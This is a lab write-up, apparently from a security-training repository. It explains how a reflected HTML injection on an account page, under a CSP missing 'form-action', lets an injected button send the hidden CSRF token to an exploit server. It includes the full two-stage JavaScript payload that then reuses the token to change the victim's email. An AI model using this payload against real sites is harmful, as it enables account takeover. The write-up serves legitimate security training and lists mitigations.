<img width="1072" height="161" alt="08-successful-email-change-redirect-response" src="https://github.com/user-attachments/assets/8c3240c1-dabd-4087-b550-41cc5954336d" /># Lab 15: Reflected XSS Protected by Very Strict CSP, with Dangling Markup Attack

![Difficulty](https://img.shields.io/badge/Difficulty-Practitioner-orange?style=flat-square)
![Status](https://img.shields.io/badge/Status-Solved-brightgreen?style=flat-square)
![Vulnerability](https://img.shields.io/badge/Vulnerability-Reflected%20XSS-red?style=flat-square)

---

## 1. Lab Objective

This lab demonstrates how an attacker can exploit a reflected HTML injection vulnerability even when a strict Content Security Policy (CSP) prevents conventional Cross-Site Scripting (XSS) attacks.

The application implements a restrictive CSP that prevents the browser from loading external subresources and executing inline JavaScript. However, the policy contains a weakness: it does not define a `form-action` directive.

The objective is to exploit this weakness to:

1. Inject a malicious button into the victim's account page.
2. Override the destination and method of the existing email-change form.
3. Make the victim's browser submit the form to an attacker-controlled exploit server.
4. Capture the victim's CSRF token.
5. Reuse the captured token to submit an authenticated email-change request.
6. Change the victim's email address to `hacker@evil-user.net`.

The lab also requires the injected button to contain the word **Click**, encouraging the simulated victim to interact with it.

## 2. Initial Investigation — Understanding the Email Change Function

I started by logging into the lab using the provided credentials:

- Username: `wiener`
- Password: `peter`

After logging in, I navigated to the **My Account** page and inspected the email-change functionality.

The original form contained the following structure:

```html
<form class="login-form"
      name="change-email-form"
      action="/my-account/change-email"
      method="POST">

    <label>Email</label>

    <input required
           type="email"
           name="email"
           value="">

    <input required
           type="hidden"
           name="csrf"
           value="CSRF_TOKEN">

    <button class="button" type="submit">
        Update email
    </button>
</form>
```

Two important details were identified:

- The email-change form submits a POST request to `/my-account/change-email`.
- A hidden input contains a CSRF token, which is required to authorize the email-change operation.

I captured the request using Burp Suite and confirmed that the application expects two parameters:

```http
POST /my-account/change-email HTTP/2

email=USER_INPUT&csrf=CSRF_TOKEN
```

This established that the CSRF token would be an important part of the eventual attack.

![Original email-change form and its hidden CSRF field](./screenshots/07-csrf-token-in-hidden-form-input.png)

## 3. Initial Approach — Bypassing Client-Side Email Validation

My first approach was to test whether the email input was vulnerable to HTML injection or reflected XSS.

The input was originally defined as:

```html
<input required type="email" name="email" value="">
```

The browser's `type="email"` attribute performs client-side email-format validation.

When I attempted to submit common XSS payloads, such as:

```html
<img src=1 onerror=alert(1)>
```

the browser's email validation prevented the submission because the input was not a valid email address.

To investigate this restriction, I opened browser DevTools and modified the input element:

```html
<input required type="text" name="email" value="">
```

Changing the input type from `email` to `text` removed the browser's built-in email-format validation.

This allowed me to submit strings containing HTML characters.

**Important observation:** Changing the input type through DevTools only modifies the current browser DOM. It does not modify the server-side application or permanently change the HTML returned by the server.

## 4. Testing the POST Reflection — Discovering HTML Encoding

After bypassing client-side validation, I submitted an input containing an HTML injection attempt.

For example:

```text
leo@gmail.com"><img src=1 onerror=alert(1)>
```

The application accepted the value and redirected the browser back to the account page.

However, the submitted value appeared in the account information as encoded text.

The returned HTML contained a structure similar to:

```html
<p>
    Your email is:
    <span id="user-email">
        leo@gmail.com&quot;&gt;&lt;img src=1 onerror=alert(1)&gt;
    </span>
</p>
```

The browser displayed the injected characters as ordinary text rather than interpreting them as HTML.

The important HTML encodings were:

| Original character | Encoded representation |
|---|---|
| `"` | `&quot;` |
| `>` | `&gt;` |
| `<` | `&lt;` |

This demonstrated that the application encoded the special characters in this particular reflection context.

### An important discovery: The email input still contained an empty value

I also inspected the email-change form after the POST request.

Despite the submitted email appearing in the account information, the form still contained:

```html
<input required type="email" name="email" value="">
```

The submitted email was not placed into the form's `value` attribute.

This was an important distinction.

There were two separate locations:

1. The account information displayed the submitted email inside a `<span>` element.
2. The email-change form contained an input whose `value` attribute remained empty.

Therefore, the POST-based reflection was not the injection point I needed.

**Conclusion:** The characters were HTML-encoded in the account information, and the submitted email was not reflected into the email input attribute. I needed to investigate another reflection point.

![Account page showing the reflected email and form in DevTools](./screenshots/06-account-page-with-injected-form-markup.png)

![HTML source showing the reflected email and hidden CSRF field](./screenshots/05-reflected-injected-input-in-account-response.png)

## 5. Discovering the Vulnerable GET Parameter

Instead of continuing to test the POST-based email-change function, I investigated whether the account page processed an email parameter directly through its URL.

I tested a URL containing an `email` query parameter:

```text
https://YOUR-LAB-ID.web-security-academy.net/my-account?email=foo@bar
```

This revealed a different reflection context.

The supplied email parameter was reflected into the email input's HTML attribute.

Conceptually, the application generated:

```html
<input required
       type="email"
       name="email"
       value="USER_INPUT">
```

Unlike the earlier POST reflection, this was an HTML attribute context.

If the application fails to correctly encode quotation marks in this context, an attacker can terminate the existing `value` attribute and inject additional HTML elements.

This was the actual injection point used in the lab.

The key realization was that I had initially been testing the wrong reflection context. The POST-based reflection displayed the submitted value as encoded text, whereas the GET-based `email` parameter allowed HTML injection into the account form.

## 6. Understanding the Content Security Policy

Before constructing the exploit, I inspected the response headers.

The application returned the following CSP:

```http
Content-Security-Policy: default-src 'self'; object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none';
```

The policy contains several directives:

| CSP directive | Meaning |
|---|---|
| `default-src 'self'` | Uses the application's own origin as the default resource source. |
| `object-src 'none'` | Prevents loading plugin-based objects such as embedded objects. |
| `style-src 'self'` | Allows stylesheets from the same origin. |
| `script-src 'self'` | Allows scripts from the same origin and blocks inline JavaScript by default. |
| `img-src 'self'` | Restricts image loading to the same origin. |
| `base-uri 'none'` | Prevents the document from using a base URL. |

The policy prevents common XSS techniques, including inline event handlers such as:

```html
<img src=1 onerror=alert(1)>
```

However, I noticed that the CSP did not contain:

```text
form-action
```

The `form-action` directive controls which destinations forms are allowed to submit to.

An important detail is that `default-src` does not provide a fallback restriction for `form-action`.

Consequently, the policy did not explicitly prevent the existing form from submitting to an external destination.

This provided an opportunity to exploit the form's native HTML behaviour without executing JavaScript on the target application.

![HTTP response headers showing the Content Security Policy](./screenshots/08-successful-email-change-redirect-response.png)

## 7. Constructing the HTML Injection — Form Hijacking

The next step was to inject a button into the vulnerable email input attribute.

The injected HTML was:

```html
"><button class=button
formaction="https://YOUR-EXPLOIT-SERVER.exploit-server.net/exploit"
formmethod="get"
type="submit">Click me</button>
```

The quotation mark at the beginning terminates the original `value` attribute.

The `>` character closes the input element.

The remaining content introduces a new button into the existing email-change form.

Two attributes are particularly important:

### `formaction`

Overrides the original form submission destination when the injected button is clicked.

The original form submits to:

```text
/my-account/change-email
```

The injected button changes the destination to:

```text
https://YOUR-EXPLOIT-SERVER.exploit-server.net/exploit
```

### `formmethod="get"`

Overrides the original POST method and causes the browser to submit the form using GET.

The injected button also uses:

```html
type="submit"
```

This explicitly makes it a form-submission button.

The word **Click** is included to satisfy the lab's requirement that the simulated victim be encouraged to click the injected element.

### Why this works despite CSP

The attack does not require an inline JavaScript event handler on the target application.

Instead, it uses native HTML form-submission behaviour.

The browser handles the form submission itself, and the missing `form-action` directive means the CSP does not explicitly restrict the external form destination.

![Injected button and overridden form attributes in the account form](./screenshots/01-exploit-server-stage-1-payload.png.png)

![Injected button rendered inside the account email form](./screenshots/03-injected-click-me-button-in-email-form.png)

## 8. Stage One — Exfiltrating the CSRF Token

The original email-change form contains a hidden CSRF input:

```html
<input required
       type="hidden"
       name="csrf"
       value="CSRF_TOKEN">
```

When the injected button is clicked, the browser submits the existing form to the exploit server.

Because the injected button specifies:

```html
formmethod="get"
```

the browser places the submitted form fields into the URL query string.

The resulting request resembles:

```http
GET /exploit?email=foo%40bar&csrf=CAPTURED_TOKEN
```

This is important because the hidden CSRF field is now visible as a query parameter in the exploit-server URL.

If the original POST method had been retained, the parameters would have been placed in the HTTP request body instead.

Using GET therefore allows the exploit server to receive the CSRF token in the URL.

I tested this manually by clicking the injected button.

The browser navigated to my exploit server, and I observed the `csrf` parameter in the address bar.

This confirmed that the first stage of the attack was working.

![Exploit server URL containing the captured CSRF parameter](./screenshots/04-exploit-server-captured-csrf-token.png)

## 9. Stage Two — Building the Automated Exploit

After confirming that the CSRF token could be exfiltrated, I implemented the complete exploit using JavaScript hosted on the exploit server.

The important idea was to combine both stages into one conditional script.

The script checks whether the current exploit-server URL contains a CSRF token.

- If the token is missing, it redirects the victim to the vulnerable account page and injects the clickable button.
- If the token is present, it extracts the token and automatically submits a new email-change request.

This means the same exploit-server script handles both stages.

### Complete exploit payload

The following is the complete payload, using my actual lab and exploit-server endpoints:

```html
<body>
<script>
// Define the URLs for the lab environment and the exploit server.
const academyFrontend = "https://0a9f00ed038b06ba801803e1004100b4.web-security-academy.net/";
const exploitServer = "https://exploit-0a03002803c0062d800a024901ec002f.exploit-server.net/exploit";

// Extract the CSRF token from the URL.
const url = new URL(location);
const csrf = url.searchParams.get('csrf');

// Check if a CSRF token was found in the URL.
if (csrf) {

    // Create the form and input elements.
    const form = document.createElement('form');
    const email = document.createElement('input');
    const token = document.createElement('input');

    // Configure the CSRF token input.
    token.name = 'csrf';
    token.value = csrf;

    // Configure the target email address.
    email.name = 'email';
    email.value = 'hacker@evil-user.net';

    // Configure the email-change request.
    form.method = 'post';
    form.action = `${academyFrontend}my-account/change-email`;

    // Append the input elements to the form.
    form.append(email);
    form.append(token);

    // Add the form to the document and submit it.
    document.documentElement.append(form);
    form.submit();

} else {

    // If no CSRF token exists, redirect to the vulnerable account page.
    // Inject a button that submits the existing form to the exploit server using GET.

    location = `${academyFrontend}my-account?email=blah@blah%22%3E%3Cbutton+class=button%20formaction=${exploitServer}%20formmethod=get%20type=submit%3EClick%20me%3C/button%3E`;
}
</script>
</body>
```

![Complete JavaScript payload stored in the exploit server's Body field](./screenshots/02-exploit-server-stage-2-csrf-submission.png)

## 10. Understanding the Conditional Logic

The script begins by extracting the current URL:

```javascript
const url = new URL(location);
const csrf = url.searchParams.get('csrf');
```

The `URL` object allows JavaScript to access query parameters.

The following statement retrieves the CSRF token:

```javascript
url.searchParams.get('csrf');
```

### First execution — No token exists

When the simulated victim initially visits the exploit server, the URL does not contain a CSRF parameter.

Therefore:

```javascript
csrf === null
```

The `else` branch executes:

```javascript
location = `${academyFrontend}my-account?email=...`;
```

This redirects the victim to the vulnerable account page.

The URL injects the malicious button into the email input's HTML attribute.

When the victim clicks **Click me**, the browser submits the existing form to the exploit server using GET.

The resulting URL now contains the victim's CSRF token.

### Second execution — Token exists

The victim's browser returns to the exploit server with a URL resembling:

```text
https://YOUR-EXPLOIT-SERVER.exploit-server.net/exploit?email=blah%40blah&csrf=CAPTURED_TOKEN
```

This time, `csrf` contains the captured token.

Therefore, the `if (csrf)` branch executes.

The script creates a new form and configures two inputs:

```javascript
token.name = 'csrf';
token.value = csrf;

email.name = 'email';
email.value = 'hacker@evil-user.net';
```

It then configures the request:

```javascript
form.method = 'post';
form.action = `${academyFrontend}my-account/change-email`;
```

The form is submitted automatically:

```javascript
document.documentElement.append(form);
form.submit();
```

The browser sends a POST request to the original email-change endpoint with:

```text
email=hacker@evil-user.net
csrf=CAPTURED_TOKEN
```

The application receives the victim's valid CSRF token and processes the email-change request.

![Account form showing the email-change request and hidden CSRF input](./screenshots/08-successful-email-change-redirect-response.png)

## 11. Final Attack Flow

The complete attack can be represented as follows:

```text
               SIMULATED VICTIM
                     |
                     v
           Visits the Exploit Server
                     |
                     v
              Is CSRF token present?
                     |
                +-----+-----+
                |           |
               NO          YES
                |           |
                v           v
        Redirect to      Extract CSRF
        vulnerable       token from URL
        account page         |
                |             v
                v        Create new form
        Inject button         |
                |             v
                v        Set email to
        Victim clicks     hacker@evil-user.net
        "Click me"            |
                |             v
                v        Add captured CSRF
        GET request            |
        to exploit server      v
                |         Submit POST request
                |             |
                +---------->  v
                        Email changed
                        successfully
```

## 12. Security Lessons Learned

This lab demonstrates several important web-security concepts.

**1. Client-side validation is not a security boundary**

Changing an input from `email` to `text` through DevTools bypasses browser-side email validation. Applications must independently validate input on the server.

**2. HTML encoding depends on the reflection context**

The email submitted through the POST endpoint was displayed in a text context and encoded. The GET-based email parameter was reflected into an HTML attribute, creating a different injection opportunity.

**3. CSP does not automatically prevent every HTML-based attack**

A restrictive CSP can block conventional JavaScript execution while leaving other browser behaviours available to an attacker.

**4. Missing `form-action` can create a security weakness**

The absence of an explicit `form-action` directive allowed the injected button to submit the existing form to an external destination.

**5. Native HTML behaviour can be abused without JavaScript execution on the target**

The injected button used `formaction` and `formmethod` to override the original form submission. This did not require an inline event handler.

**6. CSRF tokens must be protected against exfiltration**

The hidden CSRF token was included in the form submission. By changing the method to GET, the attacker could make the browser expose it in the URL.

**7. Exploits can combine multiple weaknesses**

The final attack chained HTML injection, form hijacking, missing CSP restrictions, CSRF token exfiltration, and an authenticated state-changing request.

## 13. Recommended Mitigations

The application should implement multiple layers of protection:

- Correctly context-encode untrusted input before inserting it into HTML attributes.
- Validate email addresses on the server, not only in the browser.
- Define an explicit CSP `form-action 'self'` directive to restrict form destinations.
- Avoid reflecting untrusted input into HTML without appropriate encoding.
- Protect CSRF tokens against disclosure and ensure they are validated for every state-changing request.
- Use appropriate CSRF protections, including SameSite cookie attributes where applicable.
- Apply a restrictive CSP as an additional security layer rather than relying on it as the only XSS defence.

## 14. Final Result

The lab was solved by chaining a reflected HTML injection vulnerability with a form-hijacking attack.

My initial approach focused on bypassing client-side email validation and testing conventional XSS payloads through the email-change POST request. However, the submitted email was HTML-encoded in the account information and the email input's `value` attribute remained empty.

After investigating the account page's GET-based `email` parameter, I identified the actual HTML injection point. I injected a button that overrode the original form's destination and submission method.

The first stage sent the victim's hidden CSRF token to the exploit server through a GET request. The second stage extracted that token and submitted a new POST request to the email-change endpoint, changing the victim's email to:

```text
hacker@evil-user.net
```

**Final outcome: Lab Solved.**
